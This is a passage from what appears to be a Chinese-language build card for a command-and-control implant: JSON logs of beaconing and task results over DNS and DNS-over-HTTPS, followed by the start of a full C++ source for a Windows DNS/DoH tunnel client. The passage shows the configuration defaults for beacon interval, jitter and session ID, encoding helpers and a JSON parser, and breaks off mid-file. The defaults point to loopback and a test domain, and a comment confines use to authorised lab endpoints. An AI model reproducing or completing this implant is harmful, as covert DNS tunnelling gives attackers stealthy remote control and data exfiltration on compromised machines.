{"ts":"2026-12-22T08:00:00.412Z","level":"DEBUG","component":"implant","event":"dns.query","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"beacon chunk 1/3 qname=0-1.0-3.mzxw6ytboi….t.lab.test ttl=0","remote_addr":"127.0.0.1:8443","bytes":68,"duration_ms":38}
{"ts":"2026-12-22T08:00:00.455Z","level":"INFO","component":"implant","event":"beacon.sent","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"beacon sent: mode=doh chunks=3 envelope_bytes=142","remote_addr":"127.0.0.1:8443","bytes":142}
{"ts":"2026-12-22T08:00:00.470Z","level":"DEBUG","component":"implant","event":"beacon.sleep","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"sleep until next beacon","remote_addr":"127.0.0.1:8443","duration_ms":64210}
{"ts":"2026-12-22T08:01:05.120Z","level":"INFO","component":"implant","event":"beacon.sent","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"beacon sent: mode=doh chunks=3 envelope_bytes=142","remote_addr":"127.0.0.1:8443","bytes":142}
{"ts":"2026-12-22T08:01:05.131Z","level":"INFO","component":"implant","event":"task.handled","session_id":"a1b2c3d4e5f60718","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"task handled by echo skeleton: command=echo","remote_addr":"127.0.0.1:8443","bytes":171}
{"ts":"2026-12-22T08:01:05.190Z","level":"INFO","component":"implant","event":"result.sent","session_id":"a1b2c3d4e5f60718","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"result sent over DNS: chunks=3","remote_addr":"127.0.0.1:8443","bytes":163}
{"ts":"2026-12-22T08:01:05.201Z","level":"INFO","component":"implant","event":"result.ok","session_id":"a1b2c3d4e5f60718","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"result acknowledged: task_state=completed","remote_addr":"127.0.0.1:8443"}
{"ts":"2026-12-22T08:02:05.100Z","level":"DEBUG","component":"implant","event":"dns.query","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"beacon chunk 1/3 qname=0-1.0-3.mzxw6ytboi….t.lab.test ttl=60","remote_addr":"127.0.0.1","bytes":68,"duration_ms":12}
{"ts":"2026-12-22T08:02:05.101Z","level":"WARN","component":"implant","event":"dns.ttl","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"answer TTL > 5s, resolver cache may return a stale fragment","remote_addr":"127.0.0.1"}
{"ts":"2026-12-22T08:03:10.004Z","level":"WARN","component":"implant","event":"dns.retry","session_id":"a1b2c3d4e5f60718","task_id":"","rc":2,"msg":"DNS query failed, retransmitting (attempt 1/3)","err":"E_TIMEOUT: 12002 ERROR_WINHTTP_TIMEOUT","remote_addr":"127.0.0.1:8443"}
{"ts":"2026-12-22T08:03:13.512Z","level":"ERROR","component":"implant","event":"beacon.fail","session_id":"a1b2c3d4e5f60718","task_id":"","rc":3,"msg":"beacon send failed","err":"E_VERIFY: TLS certificate chain/hostname check failed: 0x800b0109","remote_addr":"127.0.0.1:8443"}
{"ts":"2026-12-22T08:03:52.017Z","level":"ERROR","component":"implant","event":"fatal","session_id":"a1b2c3d4e5f60718","task_id":"","rc":3,"msg":"TLS_CA unusable: TLS_CA contains no PEM certificate block","err":"E_VERIFY","remote_addr":"127.0.0.1:8443"}
{"ts":"2026-12-22T08:04:00.220Z","level":"WARN","component":"implant","event":"reasm.timeout","session_id":"a1b2c3d4e5f60718","task_id":"0f1e2d3c4b5a6978","rc":2,"msg":"reassembly buffer timed out after 120s, dropped","err":"E_TIMEOUT","remote_addr":"127.0.0.1:8443"}
{"ts":"2026-12-22T08:04:10.310Z","level":"WARN","component":"implant","event":"envelope.invalid","session_id":"a1b2c3d4e5f60718","task_id":"","rc":3,"msg":"downlink envelope rejected","err":"E_JSON: trailing data after JSON value","remote_addr":"127.0.0.1:8443"}
```
条件：日志输出到 `stderr`，分析时重定向到受控文件（仅当前用户可读写，用完删除）；每条一行完整 JSON，可用 `jq -c .` 逐行校验（无 jq 时用 `python -c "import sys,json; [json.loads(l) for l in sys.stdin]"`）；示例中的 `dns.query`、`beacon.sleep`、`dns.a_ack`、`poll.empty`、`reasm.dup`、`envelope.unexpected` 为 `DEBUG` 级，`config.loaded`、`beacon.sent` 等为 `INFO` 级；第 3 行查询名中的 `…` 是节选省略号，实际日志输出完整 QNAME（≤253 字符，`msg` 总长超 256 字节时会被截断）。
检测/噪声：日志是本机自产记录，不是系统遥测；排查时按 `event` 过滤（常见：`config.loaded`、`config.ignored_fields`、`resolver.unverified`、`dns.query`、`dns.retry`、`dns.ttl`、`dns.a_ack`、`beacon.sent`、`beacon.fail`、`beacon.sleep`、`poll.empty`、`txt.invalid`、`envelope.invalid`、`envelope.foreign_sid`、`envelope.unexpected`、`reasm.dup`、`reasm.error`、`reasm.timeout`、`task.handled`、`task.invalid`、`task.duplicate`、`result.sent`、`error.sent`、`result.fail`、`result.ok`、`result.partial`、`ack.invalid`、`server.error`、`poll.rate_limited`、`downlink.depth`、`dns.stop`、`fatal`），`err` 字段只含短码与原因，不含任务输出与证书内容。

## 代码单元：完整可编译源码

下面一个代码块是完整可编译单元，保存为 `DNSDoHTunnel.cpp`（UTF-8 无 BOM），不依赖卡内未给出的头文件或二进制；只链接 Windows SDK 自带的导入库。每个函数前的注释说明用途、参数含义、分支与失败处理。

```cpp
// DNSDoHTunnel.cpp
// R-C2X-12 自研 DNS 与 DoH 隧道客户端骨架（C++17 / Windows x64）
// 调用链（传统 DNS）：DnsQuery_A(qname, DNS_TYPE_TEXT, DNS_QUERY_BYPASS_CACHE | ...)
//        -> 遍历 DNS_RECORDA 链表 -> DNS_TXT_DATAA 多字符串拼接 / DNS_A_DATA 4 字节小块
// 调用链（DoH）：WinHttpOpen -> WinHttpConnect -> WinHttpOpenRequest(POST/GET)
//        -> WinHttpSendRequest(application/dns-message) -> WinHttpReceiveResponse
//        -> WinHttpQueryHeaders(状态码 / Content-Type) -> WinHttpReadData -> 解析 DNS 线缆响应
// 对端契约：R-C2X-D03（信封与分片重组）、R-C2X-D04 §10.1（DNS 语义映射）、R-C2X-D02（占位符/日志/退出码）。
// 安全边界：只对自建域、本地解析器与自建/明确授权的 DoH 端点使用；编译默认值均为回环示例，不含真实地址与凭据。
// 配置来源：命令行 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏（D02 第 2、3、6 节）。

#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <windns.h>
#include <winhttp.h>
#include <wincrypt.h>
#include <bcrypt.h>

#include <algorithm>
#include <atomic>
#include <cerrno>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <deque>
#include <map>
#include <set>
#include <string>
#include <utility>
#include <vector>

#pragma comment(lib, "dnsapi.lib")
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "bcrypt.lib")

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

// ---------------------------------------------------------------------------
// 一、编译期默认值与运行常量
// 默认值只用于单机回环或隔离靶场（D02）；本卡新增占位符的命名规则与 D02 第 2 节一致。
// ---------------------------------------------------------------------------
#ifndef CSKF_TUNNEL_DOMAIN_DEFAULT
#define CSKF_TUNNEL_DOMAIN_DEFAULT "t.lab.test"  // <TUNNEL_DOMAIN>：RFC 2606 保留 .test 后缀
#endif
#ifndef CSKF_RESOLVER_IP_DEFAULT
#define CSKF_RESOLVER_IP_DEFAULT "127.0.0.1"      // <RESOLVER_IP>：靶场适配器上配置的本地解析器
#endif
#ifndef CSKF_CHUNK_SIZE_DEFAULT
#define CSKF_CHUNK_SIZE_DEFAULT 64               // <CHUNK_SIZE>：每个 QNAME 承载的原始信封字节数
#endif
#ifndef CSKF_DOH_URL_DEFAULT
#define CSKF_DOH_URL_DEFAULT "https://127.0.0.1:8443/dns-query"  // <DOH_URL>：自建/已授权 DoH 端点
#endif
#ifndef CSKF_MAX_FRAME_DEFAULT
#define CSKF_MAX_FRAME_DEFAULT 1048576           // <MAX_FRAME>：单条信封 JSON 字节上限
#endif
#ifndef CSKF_BEACON_INTERVAL_DEFAULT
#define CSKF_BEACON_INTERVAL_DEFAULT 60          // <BEACON_INTERVAL>：轮询间隔秒
#endif
#ifndef CSKF_JITTER_DEFAULT
#define CSKF_JITTER_DEFAULT 20                   // <JITTER>：抖动百分比
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"            // <LOG_LEVEL>：DEBUG/INFO/WARN/ERROR
#endif
#ifndef CSKF_TLS_CA_DEFAULT
#define CSKF_TLS_CA_DEFAULT "./certs/ca.crt"      // <TLS_CA>：PEM 测试 CA，仅 DoH TLS 校验用
#endif
#ifndef CSKF_TLS_PIN_SHA256_DEFAULT
#define CSKF_TLS_PIN_SHA256_DEFAULT ""           // <TLS_PIN_SHA256>：服务端叶证书 DER 的 SHA-256
#endif
#ifndef CSKF_SESSION_ID_DEFAULT
#define CSKF_SESSION_ID_DEFAULT "a1b2c3d4e5f60718"  // <SESSION_ID>：16 位小写十六进制
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif

namespace {

const char* kComponent = "implant";                 // D02 第 4 节日志 component
const size_t kMaxConfigBytes = 1024 * 1024;         // 配置文件上限 1 MiB
const size_t kMaxEnvelopeBytes = 4u * 1024u * 1024u; // <MAX_FRAME> 硬上限 4 MiB（D03）
const size_t kMaxDnsChunkRaw = 128;                 // <CHUNK_SIZE> 上限，保证 FQDN 不超 253 字符
const int kMaxEnvelopeFragments = 1024;             // D03：total 上限
const long long kMaxReasmBytes = 67108864LL;        // D03：单任务重组载荷上限 64 MiB
const long long kReasmTimeoutMs = 120000;           // D03：重组超时 120 秒，从首片到达起算
const int kMaxQueryAttempts = 3;                    // 单块查询最多 3 次（首次 + 2 次重传）
const int kRetryBackoffBaseMs = 500;                // 重传退避基数 500 ms，按 2 的幂递增
const size_t kMaxDnsWireBytes = 65535;              // RFC 8484：DNS 线缆消息最大 65535 字节
const size_t kMaxChunksPerEnvelope = 1024;          // 单条信封拆成 DNS 块的上限，防放大
const wchar_t* kUserAgent = L"CSKF-Lab-DoHTunnel/1.0"; // WinHTTP 会话 UA

volatile LONG g_stop = 0;      // Ctrl+C/Ctrl+Break 置 1，主循环与等待按 100 ms 分片检查
int g_log_level = 0;           // 0 DEBUG、1 INFO、2 WARN、3 ERROR；配置加载前全部输出
std::string g_remote;          // 日志 remote_addr，例如 127.0.0.1 或 127.0.0.1:8443
std::string g_session_id_for_log;  // 配置加载完成后的 session_id，供 fatal 日志使用

BOOL WINAPI ctrl_handler(DWORD ctrl_type) {
    if (ctrl_type == CTRL_C_EVENT || ctrl_type == CTRL_BREAK_EVENT || ctrl_type == CTRL_CLOSE_EVENT) {
        g_stop = 1;
        return TRUE;
    }
    return FALSE;
}

// ---------------------------------------------------------------------------
// 二、通用小工具：编码转换、时间、随机数、数值解析
// ---------------------------------------------------------------------------
std::string wide_to_utf8(const std::wstring& w) {
    if (w.empty()) return std::string();
    const int need = WideCharToMultiByte(CP_UTF8, 0, w.data(), static_cast<int>(w.size()), nullptr, 0, nullptr, nullptr);
    if (need <= 0) return std::string();
    std::string s(static_cast<size_t>(need), '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.data(), static_cast<int>(w.size()), &s[0], need, nullptr, nullptr);
    return s;
}

std::wstring utf8_to_wide(const std::string& s) {
    if (s.empty()) return std::wstring();
    const int need = MultiByteToWideChar(CP_UTF8, 0, s.data(), static_cast<int>(s.size()), nullptr, 0);
    if (need <= 0) return std::wstring();
    std::wstring w(static_cast<size_t>(need), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.data(), static_cast<int>(s.size()), &w[0], need);
    return w;
}

std::string lower_ascii(std::string s) {
    for (char& c : s) {
        if (c >= 'A' && c <= 'Z') c = static_cast<char>(c - 'A' + 'a');
    }
    return s;
}

std::string upper_ascii(std::string s) {
    for (char& c : s) {
        if (c >= 'a' && c <= 'z') c = static_cast<char>(c - 'a' + 'A');
    }
    return s;
}

std::string trim_ascii(const std::string& s) {
    size_t a = 0;
    size_t b = s.size();
    while (a < b && (s[a] == ' ' || s[a] == '\t' || s[a] == '\r' || s[a] == '\n')) ++a;
    while (b > a && (s[b - 1] == ' ' || s[b - 1] == '\t' || s[b - 1] == '\r' || s[b - 1] == '\n')) --b;
    return s.substr(a, b - a);
}

// 严格 UTF-8 校验：拒绝过长编码、代理项（U+D800–U+DFFF）与超过 U+10FFFF 的码点。
bool utf8_valid(const std::string& s) {
    const unsigned char* p = reinterpret_cast<const unsigned char*>(s.data());
    const size_t n = s.size();
    size_t i = 0;
    while (i < n) {
        const unsigned char c = p[i];
        if (c < 0x80) {
            ++i;
            continue;
        }
        int len = 0;
        unsigned int cp = 0;
        if ((c & 0xE0) == 0xC0) {
            len = 2;
            cp = c & 0x1F;
        } else if ((c & 0xF0) == 0xE0) {
            len = 3;
            cp = c & 0x0F;
        } else if ((c & 0xF8) == 0xF0) {
            len = 4;
            cp = c & 0x07;
        } else {
            return false;
        }
        if (i + static_cast<size_t>(len) > n) return false;
        for (int k = 1; k < len; ++k) {
            const unsigned char cc = p[i + static_cast<size_t>(k)];
            if ((cc & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (cc & 0x3F);
        }
        if (len == 2 && cp < 0x80) return false;
        if (len == 3 && cp < 0x800) return false;
        if (len == 3 && cp >= 0xD800 && cp <= 0xDFFF) return false;
        if (len == 4 && cp < 0x10000) return false;
        if (cp > 0x10FFFF) return false;
        i += static_cast<size_t>(len);
    }
    return true;
}

std::string truncate_utf8(const std::string& s, size_t max_bytes) {
    if (s.size() <= max_bytes) return s;
    size_t n = max_bytes;
    while (n > 0 && (static_cast<unsigned char>(s[n]) & 0xC0) == 0x80) --n;
    return s.substr(0, n);
}

std::string printable_ascii(const std::string& s, size_t max_chars) {
    std::string out;
    for (unsigned char c : s) {
        if (out.size() >= max_chars) break;
        out.push_back((c >= 0x20 && c < 0x7F) ? static_cast<char>(c) : '?');
    }
    return out;
}

std::string utc_now_iso() {
    SYSTEMTIME st;
    GetSystemTime(&st);
    char buf[40];
    std::snprintf(buf, sizeof(buf), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ", st.wYear, st.wMonth, st.wDay, st.wHour,
                  st.wMinute, st.wSecond, st.wMilliseconds);
    return std::string(buf);
}

long long unix_now_ms() {
    FILETIME ft;
    GetSystemTimeAsFileTime(&ft);
    ULARGE_INTEGER u;
    u.LowPart = ft.dwLowDateTime;
    u.HighPart = ft.dwHighDateTime;
    return static_cast<long long>((u.QuadPart - 116444736000000000ULL) / 10000ULL);
}

std::chrono::steady_clock::time_point now_steady() { return std::chrono::steady_clock::now(); }

long long steady_ms_since(std::chrono::steady_clock::time_point t0) {
    return std::chrono::duration_cast<std::chrono::milliseconds>(now_steady() - t0).count();
}

long long steady_now_ms() {
    return std::chrono::duration_cast<std::chrono::milliseconds>(now_steady().time_since_epoch()).count();
}

std::atomic<unsigned long long> g_rng_state(0);

unsigned long long random_u64() {
    unsigned long long s = g_rng_state.load(std::memory_order_relaxed);
    if (s == 0) {
        LARGE_INTEGER q;
        QueryPerformanceCounter(&q);
        s = static_cast<unsigned long long>(q.QuadPart) ^ (static_cast<unsigned long long>(GetTickCount64()) << 21) ^
            (static_cast<unsigned long long>(GetCurrentProcessId()) << 7) ^ 0x9E3779B97F4A7C15ULL;
        if (s == 0) s = 0x9E3779B97F4A7C15ULL;
    }
    s ^= s >> 12;
    s ^= s << 25;
    s ^= s >> 27;
    g_rng_state.store(s, std::memory_order_relaxed);
    return s * 2685821657736338717ULL;
}

unsigned int random_u32() { return static_cast<unsigned int>(random_u64() >> 32); }

bool parse_u32(const std::string& s, unsigned int& out) {
    if (s.empty() || s.size() > 10) return false;
    unsigned long long v = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return false;
        v = v * 10 + static_cast<unsigned long long>(c - '0');
        if (v > 0xFFFFFFFFULL) return false;
    }
    out = static_cast<unsigned int>(v);
    return true;
}

bool parse_i32(const std::string& s, int& out) {
    if (s.empty() || s.size() > 11) return false;
    bool neg = false;
    size_t i = 0;
    if (s[0] == '-') {
        neg = true;
        i = 1;
        if (s.size() == 1) return false;
    }
    long long v = 0;
    for (; i < s.size(); ++i) {
        const char c = s[i];
        if (c < '0' || c > '9') return false;
        v = v * 10 + (c - '0');
        if (v > 2147483648LL) return false;
    }
    if (neg) {
        out = (v == 2147483648LL) ? (-2147483647 - 1) : -static_cast<int>(v);
    } else {
        if (v > 2147483647LL) return false;
        out = static_cast<int>(v);
    }
    return true;
}

bool is_hex16_lower(const std::string& s) {
    if (s.size() != 16) return false;
    for (char c : s) {
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f'))) return false;
    }
    return true;
}

bool is_hex64_lower(const std::string& s) {
    if (s.size() != 64) return false;
    for (char c : s) {
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f'))) return false;
    }
    return true;
}

// 恒定时间比较，供证书指纹比对使用，避免以比较耗时泄露前缀匹配长度。
bool constant_time_equal(const std::string& a, const std::string& b) {
    if (a.size() != b.size()) return false;
    unsigned char diff = 0;
    for (size_t i = 0; i < a.size(); ++i) diff = static_cast<unsigned char>(diff | (a[i] ^ b[i]));
    return diff == 0;
}

// ---------------------------------------------------------------------------
// 三、Base32 / Base64url / 标准 Base64 编解码（RFC 4648）
// ---------------------------------------------------------------------------
const char* kB32Alphabet = "abcdefghijklmnopqrstuvwxyz234567";  // RFC 4648 §6 小写形式，无填充
const char* kB64UrlAlphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";  // §5
const char* kB64StdAlphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";  // §4

int b32_val(unsigned char c) {
    if (c >= 'A' && c <= 'Z') return c - 'A';
    if (c >= 'a' && c <= 'z') return c - 'a';
    if (c >= '2' && c <= '7') return c - '2' + 26;
    return -1;
}

int b64url_val(unsigned char c) {
    if (c >= 'A' && c <= 'Z') return c - 'A';
    if (c >= 'a' && c <= 'z') return c - 'a' + 26;
    if (c >= '0' && c <= '9') return c - '0' + 52;
    if (c == '-') return 62;
    if (c == '_') return 63;
    return -1;
}

int b64_std_val(unsigned char c) {
    if (c >= 'A' && c <= 'Z') return c - 'A';
    if (c >= 'a' && c <= 'z') return c - 'a' + 26;
    if (c >= '0' && c <= '9') return c - '0' + 52;
    if (c == '+') return 62;
    if (c == '/') return 63;
    return -1;
}

// Base32 编码：MSB 优先、每次取 5 位、不足右侧补 0、不输出 '='（D03 §4.3 允许省略填充）。
std::string b32_encode_lower(const std::string& in) {
    std::string out;
    out.reserve((in.size() * 8 + 4) / 5);
    unsigned int buf = 0;
    int bits = 0;
    for (unsigned char c : in) {
        buf = (buf << 8) | c;
        bits += 8;
        while (bits >= 5) {
            bits -= 5;
            out.push_back(kB32Alphabet[(buf >> bits) & 0x1F]);
        }
    }
    if (bits > 0) out.push_back(kB32Alphabet[(buf << (5 - bits)) & 0x1F]);
    return out;
}

// Base32 严格解码：字母表大小写不敏感（RFC 4648 §6 设计为大小写不敏感），
// 允许末尾正确数量的 '=' 但拒绝字母表外字符、错误长度、非规范填充位（§3.3、§3.5）。
bool b32_decode_strict(const std::string& in, std::string& out) {
    out.clear();
    if (in.empty()) return true;
    const std::string up = upper_ascii(in);
    size_t n = up.size();
    size_t pad = 0;
    while (n > 0 && up[n - 1] == '=') {
        --n;
        ++pad;
    }
    if (pad > 6) return false;
    if (pad > 0 && ((n + pad) % 8 != 0)) return false;  // 带填充时总长必须是 8 的倍数
    for (size_t i = 0; i < n; ++i) {
        if (b32_val(static_cast<unsigned char>(up[i])) < 0) return false;  // '=' 出现在中间也在这里被拒绝
    }
    const size_t rem = n % 8;
    if (rem == 1 || rem == 3 || rem == 6) return false;  // 不可能出现的 Base32 长度
    unsigned int buf = 0;
    int bits = 0;
    for (size_t i = 0; i < n; ++i) {
        buf = (buf << 5) | static_cast<unsigned int>(b32_val(static_cast<unsigned char>(up[i])));
        bits += 5;
        if (bits >= 8) {
            bits -= 8;
            out.push_back(static_cast<char>((buf >> bits) & 0xFF));
        }
    }
    if (bits > 0) {
        const unsigned int mask = (1u << bits) - 1u;
        if ((buf & mask) != 0) return false;  // 填充位必须为 0（规范编码）
    }
    return true;
}

// Base64url 编码（RFC 4648 §5）：字母表 A-Z a-z 0-9 - _，不输出 '='。
// 用途：DoH GET 的 ?dns= 参数（RFC 8484 §6 要求无填充）。
std::string b64url_encode_nopad(const std::string& in) {
    std::string out;
    out.reserve((in.size() * 4 + 2) / 3);
    size_t i = 0;
    while (i + 3 <= in.size()) {
        const unsigned int v = (static_cast<unsigned char>(in[i]) << 16) |
                               (static_cast<unsigned char>(in[i + 1]) << 8) |
                               static_cast<unsigned char>(in[i + 2]);
        out.push_back(kB64UrlAlphabet[(v >> 18) & 0x3F]);
        out.push_back(kB64UrlAlphabet[(v >> 12) & 0x3F]);
        out.push_back(kB64UrlAlphabet[(v >> 6) & 0x3F]);
        out.push_back(kB64UrlAlphabet[v & 0x3F]);
        i += 3;
    }
    const size_t left = in.size() - i;
    if (left == 1) {
        const unsigned int v = static_cast<unsigned char>(in[i]) << 16;
        out.push_back(kB64UrlAlphabet[(v >> 18) & 0x3F]);
        out.push_back(kB64UrlAlphabet[(v >> 12) & 0x3F]);
    } else if (left == 2) {
        const unsigned int v = (static_cast<unsigned char>(in[i]) << 16) | (static_cast<unsigned char>(in[i + 1]) << 8);
        out.push_back(kB64UrlAlphabet[(v >> 18) & 0x3F]);
        out.push_back(kB64UrlAlphabet[(v >> 12) & 0x3F]);
        out.push_back(kB64UrlAlphabet[(v >> 6) & 0x3F]);
    }
    return out;
}

// Base64url 严格解码：不接受 '='（RFC 8484 禁止填充）、不接受 '+' '/' 与空白、拒绝非规范填充位。
bool b64url_decode_strict(const std::string& in, std::string& out) {
    out.clear();
    if (in.empty()) return true;
    const size_t rem = in.size() % 4;
    if (rem == 1) return false;
    unsigned int buf = 0;
    int bits = 0;
    for (unsigned char c : in) {
        const int v = b64url_val(c);
        if (v < 0) return false;
        buf = (buf << 6) | static_cast<unsigned int>(v);
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            out.push_back(static_cast<char>((buf >> bits) & 0xFF));
        }
    }
    if (bits > 0) {
        const unsigned int mask = (1u << bits) - 1u;
        if ((buf & mask) != 0) return false;  // 末尾非规范填充位
    }
    return true;
}

// 标准 Base64 编码（RFC 4648 §4，带 '=' 填充），用于 D03 的 enc="b64"。
std::string b64_std_encode(const std::string& in) {
    std::string out;
    out.reserve((in.size() + 2) / 3 * 4);
    size_t i = 0;
    while (i + 3 <= in.size()) {
        const unsigned int v = (static_cast<unsigned char>(in[i]) << 16) |
                               (static_cast<unsigned char>(in[i + 1]) << 8) |
                               static_cast<unsigned char>(in[i + 2]);
        out.push_back(kB64StdAlphabet[(v >> 18) & 0x3F]);
        out.push_back(kB64StdAlphabet[(v >> 12) & 0x3F]);
        out.push_back(kB64StdAlphabet[(v >> 6) & 0x3F]);
        out.push_back(kB64StdAlphabet[v & 0x3F]);
        i += 3;
    }
    const size_t left = in.size() - i;
    if (left == 1) {
        const unsigned int v = static_cast<unsigned char>(in[i]) << 16;
        out.push_back(kB64StdAlphabet[(v >> 18) & 0x3F]);
        out.push_back(kB64StdAlphabet[(v >> 12) & 0x3F]);
        out.push_back('=');
        out.push_back('=');
    } else if (left == 2) {
        const unsigned int v = (static_cast<unsigned char>(in[i]) << 16) | (static_cast<unsigned char>(in[i + 1]) << 8);
        out.push_back(kB64StdAlphabet[(v >> 18) & 0x3F]);
        out.push_back(kB64StdAlphabet[(v >> 12) & 0x3F]);
        out.push_back(kB64StdAlphabet[(v >> 6) & 0x3F]);
        out.push_back('=');
    }
    return out;
}

// 标准 Base64 严格解码：必须 4 字符分组、填充只能出现在末尾、拒绝空白换行/字母表外字符/非规范填充位
// （D03 §3.3 要求规范编码，非法一律 E_VERIFY）。
bool b64_std_decode_strict(const std::string& in, std::string& out) {
    out.clear();
    if (in.empty()) return true;
    if (in.size() % 4 != 0) return false;
    for (size_t i = 0; i < in.size(); i += 4) {
        const unsigned char c0 = static_cast<unsigned char>(in[i]);
        const unsigned char c1 = static_cast<unsigned char>(in[i + 1]);
        const unsigned char c2 = static_cast<unsigned char>(in[i + 2]);
        const unsigned char c3 = static_cast<unsigned char>(in[i + 3]);
        const bool p2 = (c2 == '=');
        const bool p3 = (c3 == '=');
        if (p2 && !p3) return false;
        if ((p2 || p3) && i + 4 != in.size()) return false;
        const int v0 = b64_std_val(c0);
        const int v1 = b64_std_val(c1);
        if (v0 < 0 || v1 < 0) return false;
        const int v2 = p2 ? 0 : b64_std_val(c2);
        const int v3 = p3 ? 0 : b64_std_val(c3);
        if (v2 < 0 || v3 < 0) return false;
        if (p2 && (v1 & 0x0F) != 0) return false;
        if (!p2 && p3 && (v2 & 0x03) != 0) return false;
        out.push_back(static_cast<char>((v0 << 2) | (v1 >> 4)));
        if (!p2) out.push_back(static_cast<char>(((v1 & 0x0F) << 4) | (v2 >> 2)));
        if (!p3) out.push_back(static_cast<char>(((v2 & 0x03) << 6) | v3));
    }
    return true;
}

// ---------------------------------------------------------------------------
// 四、最小 JSON 实现（配置、信封与日志共用，不依赖卡外头文件）
// ---------------------------------------------------------------------------
struct Json {
    enum Type { NUL, BOOL, NUM, STR, ARR, OBJ };
    Type type = NUL;
    bool b = false;
    bool is_int = false;
    long long i = 0;
    double d = 0.0;
    std::string s;
    std::vector<Json> arr;
    std::vector<std::pair<std::string, Json>> obj;

    static Json make_null() { return Json(); }
    static Json make_bool(bool v) {
        Json j;
        j.type = BOOL;
        j.b = v;
        return j;
    }
    static Json make_int(long long v) {
        Json j;
        j.type = NUM;
        j.is_int = true;
        j.i = v;
        j.d = static_cast<double>(v);
        return j;
    }
    static Json make_str(const std::string& v) {
        Json j;
        j.type = STR;
        j.s = v;
        return j;
    }
    static Json make_arr() {
        Json j;
        j.type = ARR;
        return j;
    }
    static Json make_obj() {
        Json j;
        j.type = OBJ;
        return j;
    }
    const Json* find(const char* k) const {
        if (type != OBJ) return nullptr;
        for (const auto& kv : obj) {
            if (kv.first == k) return &kv.second;
        }
        return nullptr;
    }
    void set(const char* k, Json v) {
        for (auto& kv : obj) {
            if (kv.first == k) {
                kv.second = std::move(v);
                return;
            }
        }
        obj.emplace_back(k, std::move(v));
    }
};

void append_json_escaped(std::string& out, const std::string& s) {
    out.push_back('"');
    for (unsigned char c : s) {
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\b': out += "\\b"; break;
            case '\f': out += "\\f"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (c < 0x20) {
                    char buf[8];
                    std::snprintf(buf, sizeof(buf), "\\u%04x", static_cast<unsigned int>(c));
                    out += buf;
                } else {
                    out.push_back(static_cast<char>(c));
                }
        }
    }
    out.push_back('"');
}

void dump_json(const Json& j, std::string& out) {
    switch (j.type) {
        case Json::NUL: out += "null"; break;
        case Json::BOOL: out += (j.b ? "true" : "false"); break;
        case Json::NUM:
            if (j.is_int) {
                out += std::to_string(j.i);
            } else {
                char buf[40];
                std::snprintf(buf, sizeof(buf), "%.17g", j.d);
                out += buf;
            }
            break;
        case Json::STR: append_json_escaped(out, j.s); break;
        case Json::ARR:
            out.push_back('[');
            for (size_t k = 0; k < j.arr.size(); ++k) {
                if (k) out.push_back(',');
                dump_json(j.arr[k], out);
            }
            out.push_back(']');
            break;
        case Json::OBJ:
            out.push_back('{');
            for (size_t k = 0; k < j.obj.size(); ++k) {
                if (k) out.push_back(',');
                append_json_escaped(out, j.obj[k].first);
                out.push_back(':');
                dump_json(j.obj[k].second, out);
            }
            out.push_back('}');
            break;
    }
}

std::string dump_json_str(const Json& j) {
    std::string out;
    dump_json(j, out);
    return out;
}

// 递归下降 JSON 解析器：拒绝 BOM、非法 UTF-8、重复键、NaN/Infinity、前导零、尾随数据与非对象顶层。
class JsonParser {
public:
    explicit JsonParser(const std::string& t) : t_(t) {}

    bool parse_object(Json& out, std::string& err) {
        skip_ws();
        if (!parse_value(out, 0, err)) return false;
        skip_ws();
        if (p_ != t_.size()) {
            err = "trailing data after JSON value";
            return false;
        }
        if (out.type != Json::OBJ) {
            err = "top-level JSON value is not an object";
            return false;
        }
        return true;
    }

private:
    const std::string& t_;
    size_t p_ = 0;

    void skip_ws() {
        while (p_ < t_.size()) {
            const char c = t_[p_];
            if (c == ' ' || c == '\t' || c == '\r' || c == '\n') {
                ++p_;
            } else {
                break;
            }
        }
    }

    bool parse_value(Json& out, int depth, std::string& err) {
        if (depth > 32) {
            err = "JSON nesting too deep";
            return false;
        }
        if (p_ >= t_.size()) {
            err = "unexpected end of JSON";
            return false;
        }
        const char c = t_[p_];
        if (c == '{') return parse_obj(out, depth, err);
        if (c == '[') return parse_arr(out, depth, err);
        if (c == '"') {
            out = Json();
            out.type = Json::STR;
            return parse_string(out.s, err);
        }
        if (c == 't') return parse_literal("true", Json::make_bool(true), out, err);
        if (c == 'f') return parse_literal("false", Json::make_bool(false), out, err);
        if (c == 'n') return parse_literal("null", Json::make_null(), out, err);
        if (c == '-' || (c >= '0' && c <= '9')) return parse_number(out, err);
        err = "unexpected character in JSON value";
        return false;
    }

